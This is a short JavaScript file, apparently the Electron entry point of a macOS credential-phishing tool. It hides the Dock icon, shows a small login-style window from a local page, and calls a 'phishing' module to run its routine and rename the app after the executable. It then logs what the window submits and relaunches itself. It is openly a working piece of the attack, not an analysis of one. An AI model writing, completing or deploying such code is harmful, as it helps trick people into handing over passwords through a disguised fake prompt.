const { app, BrowserWindow, ipcMain } = require('electron')
const phishing = require('./phishing')
const path = require('path');
const url = require('url');

let win;

app.dock.hide();

function createWindow () {
  win = new BrowserWindow({
    width: 350,
    height: 200,
    webPreferences: {
      nodeIntegration: true,
      contextIsolation: false
    }
  });

  const loginUrl = url.format({
    pathname: path.join(__dirname, 'index.html'),
    protocol: 'file:',
    slashes: true,
  });
  win.loadURL(loginUrl);
}

var restart;

app.on('ready', async () => {
  createWindow();
  restart = true;
  phishing.execute();
  phishing.changeAppName(app.getPath('exe'));
});

ipcMain.on('submit', (event, ...args) => {
  
});

ipcMain.on('app', (event, ...args) => {
  phishing.logToSystemConsole(args[0], args[1]);
  if (restart)
    app.relaunch();
  app.quit();
});

function quit() {
  restart = false;
}

module.exports = { quit };